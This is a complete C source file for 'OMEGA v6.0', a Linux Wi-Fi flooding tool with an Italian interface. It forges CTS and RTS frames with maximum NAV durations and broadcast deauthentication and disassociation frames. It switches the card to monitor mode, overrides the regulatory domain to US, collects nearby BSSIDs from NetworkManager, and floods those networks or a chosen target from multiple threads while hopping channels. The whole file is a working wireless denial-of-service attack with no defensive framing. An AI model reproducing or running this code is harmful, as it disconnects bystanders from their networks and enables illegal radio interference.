#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <linux/if.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <signal.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <errno.h>
#include <linux/if_ether.h>


#define RT_HDR \
    0x00, 0x00, 0x12, 0x00, 0x2e, 0x48, 0x00, 0x00, \
    0x00, 0x02, 0x6c, 0x09, 0xa0, 0x00, 0xbe, 0x01, \
    0x08, 0x00  // Byte 16-17: TX Flags (0x0008 = No-ACK)

// ======================== PACCHETTI ========================

unsigned char cts_sniper[] = {
    RT_HDR,
    0xc4, 0x00,                         // FC: CTS
    0xff, 0x7f,                         // Duration: 32767us (Max NAV timer)
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff  // RA: broadcast
};


unsigned char rts_sniper[] = {
    RT_HDR,
    0xb4, 0x00,                         // FC: RTS
    0xff, 0x7f,                         // Duration: 32767us
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // RA
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff  // TA
};


unsigned char deauth_killer[] = {
    RT_HDR,
    0xc0, 0x00,                         // FC: Deauth
    0x3a, 0x01,                         // Duration
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // DA
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // SA
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // BSSID
    0x00, 0x00,                         // Seq
    0x07, 0x00                          // Reason code 7 (Class 3 frame from non-assoc STA)
};

unsigned char disassoc_killer[] = {
    RT_HDR,
    0xa0, 0x00,                         // FC: Disassoc
    0x3a, 0x01,                         // Duration
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00,
    0x06, 0x00                          // Reason 6 (Class 2 frame from non-auth STA)
};

// ======================== COLORI ========================
#define RED     "\x1b[31m"
#define GREEN   "\x1b[32m"
#define YELLOW  "\x1b[33m"
#define BLUE    "\x1b[34m"
#define MAGENTA "\x1b[35m"
#define CYAN    "\x1b[36m"
#define RESET   "\x1b[0m"
#define BOLD    "\x1b[1m"

// ======================== CANALI ========================
int channels[100] = {
    1,6,11,1,6,11,1,6,11,1,6,11,  // 2.4GHz 
    36,40,44,48,149,153,157,161,165  // 5GHz
};
int num_channels = 21;
int num_threads_default = 2;

volatile int running = 1;
volatile int hopping = 0; 
int current_chan = 1;
unsigned long long global_total = 0;
unsigned char target_bssid[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
int targeted = 0;
FILE *log_fp = NULL;

unsigned char discovered_bssids[100][6];
int num_discovered_bssids = 0;
char ifname_global[IFNAMSIZ];
int global_ifindex = 0;

typedef struct {
    unsigned char *data;
    int len;
    char *name;
} packet_def;

packet_def packets[] = {
    {cts_sniper,       sizeof(cts_sniper),      "CTS"},
    {rts_sniper,       sizeof(rts_sniper),      "RTS"},
    {deauth_killer,    sizeof(deauth_killer),   "DEAUTH"},
    {disassoc_killer,  sizeof(disassoc_killer), "DISASSOC"},
};
int num_packet_types = sizeof(packets) / sizeof(packets[0]);

// ======================== APPLICA BSSID TARGET ========================
void apply_target(unsigned char *buf, int len, unsigned char *mac) {

    int freq = 2412;
    if (current_chan >= 1 && current_chan <= 14) {
        freq = (current_chan == 14) ? 2484 : 2407 + (current_chan * 5);
        buf[12] = 0x20; buf[13] = 0x04; // 2GHz spectrum flags
    } else if (current_chan >= 32 && current_chan <= 177) {
        freq = 5000 + (current_chan * 5);
        buf[12] = 0x40; buf[13] = 0x01; // 5GHz spectrum flags
    }
    buf[10] = freq & 0xFF;
    buf[11] = (freq >> 8) & 0xFF;

    if (!mac) return;
    unsigned char *wlan = buf + 18;
    unsigned char fc = wlan[0];
    
    // Per deauth e disassoc: SA e BSSID sono il router
    if (fc == 0xc0 || fc == 0xa0) {
        memcpy(wlan + 10, mac, 6);   // SA
        memcpy(wlan + 16, mac, 6);   // BSSID
    }
    // Per CTS: RA (Recipient)
    else if (fc == 0xc4) {
        memcpy(wlan + 4, mac, 6);
    }
    // Per RTS: RA (Recipient), TA 
    else if (fc == 0xb4) {
        memcpy(wlan + 4, mac, 6);
        memcpy(wlan + 10, mac, 6);
    }
}

// ======================== FUNZIONI ========================
void check_root() {
    if (getuid() != 0) {
        fprintf(stderr, RED BOLD "[!] SERVE ROOT.\n" RESET);
        exit(1);
    }
}

int interface_exists(const char *ifname) {
    struct ifreq ifr;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return 0;
    strncpy(ifr.ifr_name, ifname, IFNAMSIZ);
    int res = ioctl(s, SIOCGIFFLAGS, &ifr);
    close(s);
    return (res != -1);
}

float get_cpu_temperature() {
    FILE *fp = fopen("/sys/class/thermal/thermal_zone0/temp", "r");
    if (!fp) return 0.0f;
    int temp;
    if (fscanf(fp, "%d", &temp) != 1) temp = 0;
    fclose(fp);
    return temp / 1000.0f;
}

long long current_time_ms() {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

void parse_mac(const char *mac_str, unsigned char *mac_out) {
    sscanf(mac_str, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &mac_out[0], &mac_out[1], &mac_out[2],
           &mac_out[3], &mac_out[4], &mac_out[5]);
}

void print_banner() {
    printf("\033[2J\033[H");
    printf(CYAN BOLD);
    printf("  ██████╗ ███╗   ███╗███████╗ ██████╗  █████╗ \n");
    printf(" ██╔═══██╗████╗ ████║██╔════╝██╔════╝ ██╔══██╗\n");
    printf(" ██║   ██║██╔████╔██║█████╗  ██║  ███╗███████║\n");
    printf(" ██║   ██║██║╚██╔╝██║██╔══╝  ██║   ██║██╔══██║\n");
    printf(" ╚██████╔╝██║ ╚═╝ ██║███████╗╚██████╔╝██║  ██║\n");
    printf("  ╚═════╝ ╚═╝     ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝\n");
    printf("         " RED "OMEGA v6.0 " CYAN " - By Marchy\n" RESET);
    printf("------------------------------------------------\n");
}

int sigint_count = 0;
void signal_handler(int sig) {
    sigint_count++;
    if (sigint_count >= 2) {
        printf(RED "\n[!] USCITA FORZATA.\n" RESET);
        _exit(1);
    }
    running = 0;
    printf(YELLOW "\n[*] CTRL+C Chiusura in corso... (Premi ancora per forzare)\n" RESET);
}

// ======================== THREAD FLOODER ========================
void *flood_thread(void *arg) {
    int tid = *(int *)arg;
    unsigned int seed = time(NULL) ^ getpid() ^ (tid * 12345);
    
    // Ogni thread ha il suo socket dedicato per evitare contention
    // Usiamo protocollo 0 per evitare di ricevere pacchetti (solo invio)
    int thread_sock = socket(AF_PACKET, SOCK_RAW, 0);
    if (thread_sock < 0) return NULL;

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = global_ifindex;
    sll.sll_protocol = 0;
    bind(thread_sock, (struct sockaddr *)&sll, sizeof(sll));

    // Bypass del queuing discipline del kernel per massima velocità
    int one = 1;
    setsockopt(thread_sock, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one));
    
    // Buffer enorme
    int sndbuf = 8 * 1024 * 1024;
    setsockopt(thread_sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    // Prepara buffer locali
    unsigned char bufs[5][128];
    int lens[5];
    for (int i = 0; i < num_packet_types; i++) {
        lens[i] = packets[i].len;
        memcpy(bufs[i], packets[i].data, lens[i]);
    }
    
    while (running) {
        while (hopping && running) usleep(1000);
        

        unsigned char *mac_to_use = NULL;
        if (targeted) mac_to_use = target_bssid;
        else if (num_discovered_bssids > 0) mac_to_use = discovered_bssids[rand_r(&seed) % num_discovered_bssids];

        for (int b = 0; b < 10 && running; b++) {
            for (int type = 0; type < num_packet_types; type++) {
                unsigned char buf[128];
                memcpy(buf, bufs[type], lens[type]);
                
                if (mac_to_use) apply_target(buf, lens[type], mac_to_use);
                
                send(thread_sock, buf, lens[type], 0);
                __sync_fetch_and_add(&global_total, 1);
            }
        }

        usleep(1500);
    }
    close(thread_sock);
    return NULL;
}



void set_channel_iw(const char *ifname, int chan) {
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "iw dev %s set channel %d 2>/dev/null", ifname, chan);
    system(cmd);
}

// ======================== MAIN ========================
int main(int argc, char *argv[]) {
    check_root();
    print_banner();
    
    char ifname[IFNAMSIZ] = "wlan0";
    int num_threads = 2;
    int channel_hold_ms = 1000; 
    int manual_channel = 0;
    char bssid_str[32] = {0};
    
    // ---- SELEZIONE INTERFACCIA ----
    if (argc < 2) {
        printf(CYAN "[*] Interfacce wireless:\n" RESET);
        FILE *fp = popen("iw dev 2>/dev/null | grep Interface | awk '{print $2}'", "r");
        if (!fp) { fprintf(stderr, "Errore listing\n"); return 1; }
        
        char iflist[10][IFNAMSIZ];
        int ifcount = 0;
        while (fgets(iflist[ifcount], IFNAMSIZ, fp) && ifcount < 10) {
            iflist[ifcount][strcspn(iflist[ifcount], "\n")] = 0;
            printf("  [%d] %s\n", ifcount + 1, iflist[ifcount]);
            ifcount++;
        }
        pclose(fp);
        
        if (ifcount == 0) { fprintf(stderr, RED "[!] Nessuna interfaccia.\n" RESET); return 1; }
        
        printf(YELLOW "[?] Scegli (1-%d): " RESET, ifcount);
        int ch;
        if (scanf("%d", &ch) != 1 || ch < 1 || ch > ifcount) return 1;
        strncpy(ifname, iflist[ch - 1], IFNAMSIZ - 1);
        
        getchar(); 
        
        char input_buf[64];
        printf(YELLOW "[?] Threads (default 2): " RESET);
        fgets(input_buf, 63, stdin);
        if (input_buf[0] != '\n') {
            int t = atoi(input_buf);
            if (t > 0 && t <= 16) num_threads = t;
        }
        
        printf(YELLOW "[?] Millisecondi per canale (default 1000): " RESET);
        fgets(input_buf, 63, stdin);
        if (input_buf[0] != '\n') {
            int m = atoi(input_buf);
            if (m > 100) channel_hold_ms = m;
        }
        
        printf(YELLOW "[?] Canali target (es: '44', '36 40 44', invio per auto-scan): " RESET);
        fgets(input_buf, 63, stdin);
        if (input_buf[0] != '\n') {
            char *token = strtok(input_buf, " ,\n");
            int temp_c = 0;
            while (token && temp_c < 100) {
                int ch = atoi(token);
                if (ch > 0) {
                    channels[temp_c++] = ch;
                }
                token = strtok(NULL, " ,\n");
            }
            if (temp_c > 0) {
                manual_channel = 1;
                num_channels = temp_c;
                printf(GREEN "[+] Canali bloccati su: ");
                for(int i=0; i<num_channels; i++) printf("%d ", channels[i]);
                printf("\n" RESET);
            }
        }
        
        // BSSID
        printf(YELLOW "[?] BSSID target (invio per broadcast): " RESET);
        fgets(bssid_str, 31, stdin);
        bssid_str[strcspn(bssid_str, "\n")] = 0;
        if (strlen(bssid_str) > 10 && strstr(bssid_str, ":")) {
            targeted = 1;
            parse_mac(bssid_str, target_bssid);
        }
    } else {
        strncpy(ifname, argv[1], IFNAMSIZ - 1);
        if (argc >= 3 && strstr(argv[2], ":")) {
            targeted = 1;
            parse_mac(argv[2], target_bssid);
        } else if (argc >= 3) {
            num_threads = atoi(argv[2]);
        }
        if (argc >= 4 && !targeted && strstr(argv[3], ":")) {
            targeted = 1;
            parse_mac(argv[3], target_bssid);
        }
        if (argc >= 5) channel_hold_ms = atoi(argv[4]);
    }
    
    if (!interface_exists(ifname)) {
        fprintf(stderr, RED "[!] %s non esiste.\n" RESET, ifname);
        return 1;
    }
    
    signal(SIGINT, signal_handler);
    srand(time(NULL) ^ getpid());
    
    printf(CYAN "[*] Setup %s...\n" RESET, ifname);
    
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "ip link set %s down 2>/dev/null; iw dev %s set type managed 2>/dev/null; ip link set %s up 2>/dev/null", ifname, ifname, ifname);
    system(cmd);
    usleep(300000); 
    

    if (!targeted && manual_channel == 0) {
        printf(CYAN "[*] Lettura reti attive da NetworkManager...\n" RESET);
        FILE *fp = popen("nmcli -f BSSID,CHAN dev wifi 2>/dev/null | tail -n +2", "r");
        if (fp) {
            int temp_channels[100];
            int temp_count = 0;
            char line[256];
            while (fgets(line, sizeof(line), fp)) {
                char bssid_str[32];
                int ch;
                if (sscanf(line, "%17s %d", bssid_str, &ch) == 2) {
                    if (ch > 0 && temp_count < 100) {
                        int dup = 0;
                        for (int i=0; i<temp_count; i++) if (temp_channels[i] == ch) dup = 1;
                        if (!dup) temp_channels[temp_count++] = ch;
                    }
                    if (num_discovered_bssids < 100) {
                        parse_mac(bssid_str, discovered_bssids[num_discovered_bssids++]);
                    }
                }
            }
            pclose(fp);
            
            if (temp_count > 0) {
                int fallback_5g[] = {36, 40, 44, 48, 149};
                for(int i=0; i<5; i++) {
                    int dup = 0;
                    for (int j=0; j<temp_count; j++) if(temp_channels[j] == fallback_5g[i]) dup = 1;
                    if(!dup && temp_count < 100) temp_channels[temp_count++] = fallback_5g[i];
                }
                
                num_channels = temp_count;
                memcpy(channels, temp_channels, temp_count * sizeof(int));
                printf(GREEN "[+] Trovati %d canali attivi (inclusi fallback 5GHz): ", temp_count);
                for(int i=0; i<temp_count; i++) printf("%d ", channels[i]);
                printf("\n" RESET);
            } else {
                printf(YELLOW "[!] Nessuna rete in cache. Uso la lista canali di default.\n" RESET);
            }
        }
    }
    
    // Stop servizi che interferiscono con Monitor Mode
    system("systemctl stop NetworkManager wpa_supplicant 2>/dev/null");
    
    printf(YELLOW "[*] Configurazione Monitor Mode...\n" RESET);
    snprintf(cmd, sizeof(cmd), "ip link set %s down", ifname); system(cmd);
    snprintf(cmd, sizeof(cmd), "iw dev %s set type monitor", ifname); 
    if (system(cmd) != 0) {
        printf(RED "[!] ERRORE: 'iw dev set type monitor' fallito.\nLa scheda è in uso (es. wpa_supplicant) o non supporta la monitor mode!\n" RESET);
    }
    snprintf(cmd, sizeof(cmd), "ip link set %s up", ifname); system(cmd);
    usleep(500000);
    
    system("iw reg set US 2>/dev/null");
    snprintf(cmd, sizeof(cmd), "iw dev %s set power_save off 2>/dev/null", ifname);
    system(cmd);
    
    struct sched_param sp;
    sp.sched_priority = sched_get_priority_max(SCHED_FIFO);
    sched_setscheduler(0, SCHED_FIFO, &sp);
    setpriority(PRIO_PROCESS, 0, -20);
    mlockall(MCL_CURRENT | MCL_FUTURE);
    
    strncpy(ifname_global, ifname, IFNAMSIZ - 1);

    int temp_sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, ifname, IFNAMSIZ);
    ioctl(temp_sock, SIOCGIFINDEX, &ifr);
    global_ifindex = ifr.ifr_ifindex;
    close(temp_sock);
    
    // Log
    log_fp = fopen("omega_flooder.log", "a");
    if (log_fp) {
        time_t t = time(NULL);
        fprintf(log_fp, "\n=== OMEGA v6.0: %s", ctime(&t));
        fprintf(log_fp, "IF: %s | Threads: %d | Target: %s | Hold: %dms\n",
                ifname, num_threads, targeted ? "SPECIFICO" : "BROADCAST", channel_hold_ms);
    }
    
    // ---- STATS ----
    printf(GREEN BOLD "\n[+] OMEGA ATTIVO su %s [%d threads]\n" RESET, ifname, num_threads);
    if (targeted)
        printf(MAGENTA "[!] TARGET: %02x:%02x:%02x:%02x:%02x:%02x\n" RESET,
               target_bssid[0], target_bssid[1], target_bssid[2],
               target_bssid[3], target_bssid[4], target_bssid[5]);
    printf(CYAN "[*] Canali: %d | Stay: %dms per canale\n" RESET, num_channels, channel_hold_ms);
    printf("------------------------------------------------\n");
    
    // ---- AVVIA THREAD ----
    int nthreads = (num_threads > 16) ? 16 : num_threads;
    pthread_t threads[16];
    int tids[16];
    for (int t = 0; t < nthreads; t++) {
        tids[t] = t;
        pthread_create(&threads[t], NULL, flood_thread, &tids[t]);
    }
    
    // ---- MAIN LOOP:  ----
    int c_idx = 0;
    unsigned long long last_total = 0;
    long long last_time = current_time_ms();
    unsigned long long peak_pps = 0;
    current_chan = channels[0];
    
    // primo canale
    set_channel_iw(ifname, current_chan);
    usleep(200000); // Aspetta che la scheda si sincronizzi
    long long start = current_time_ms();
    
    while (running) {
        long long now = current_time_ms();

        if ((now - start) >= channel_hold_ms) {
            hopping = 1;      
            usleep(15000);    
            
            c_idx++;
            current_chan = channels[c_idx % num_channels];
            set_channel_iw(ifname, current_chan);
            
            usleep(20000);    
            start = current_time_ms();
            hopping = 0;      
        }
        
        if (now - last_time >= 1000) {
            unsigned long long diff = global_total - last_total;
            double pps = (double)diff;
            if (pps > peak_pps && pps < 100000000) peak_pps = (unsigned long long)pps;
            float temp = get_cpu_temperature();
            
            printf("\r" BOLD BLUE "[*]" RESET
                   " CH:" YELLOW "%-3d" RESET
                   " | PKTS:" CYAN "%-8llu" RESET
                   " | PPS:" GREEN "%-7llu" RESET
                   " | PEAK:" MAGENTA "%-7llu" RESET
                   " | CPU:" RED "%.1f°C" RESET
                   " | " BOLD RED "%dTHR" RESET "   ",
                   current_chan, global_total, (unsigned long long)pps, peak_pps, temp, nthreads);
            fflush(stdout);
            
            if (log_fp)
                fprintf(log_fp, "[%lld] CH:%d PKTS:%llu PPS:%llu\n",
                        now/1000, current_chan, global_total, (unsigned long long)pps);
            
            last_total = global_total;
            last_time = now;
        }
    }
    
    // ---- CLEANUP ----
    printf(YELLOW "\n[*] Cleanup e ripristino in corso (ATTENDERE)...\n" RESET);
    running = 0;
    
    
    if (log_fp) {
        time_t t = time(NULL);
        fprintf(log_fp, "=== FINE: %s", ctime(&t));
        fprintf(log_fp, "Totale: %llu | Peak: %llu\n", global_total, peak_pps);
        fclose(log_fp);
    }
    
    snprintf(cmd, sizeof(cmd),
             "ip link set %s down 2>/dev/null; "
             "iw dev %s set type managed 2>/dev/null; "
             "ip link set %s up 2>/dev/null",
             ifname, ifname, ifname);
    system(cmd);
    system("systemctl start NetworkManager 2>/dev/null");
    
    printf(GREEN BOLD "\n[+] FINE. PKTS: %llu | PEAK PPS: %llu\n" RESET, global_total, peak_pps);
    
    return 0;
}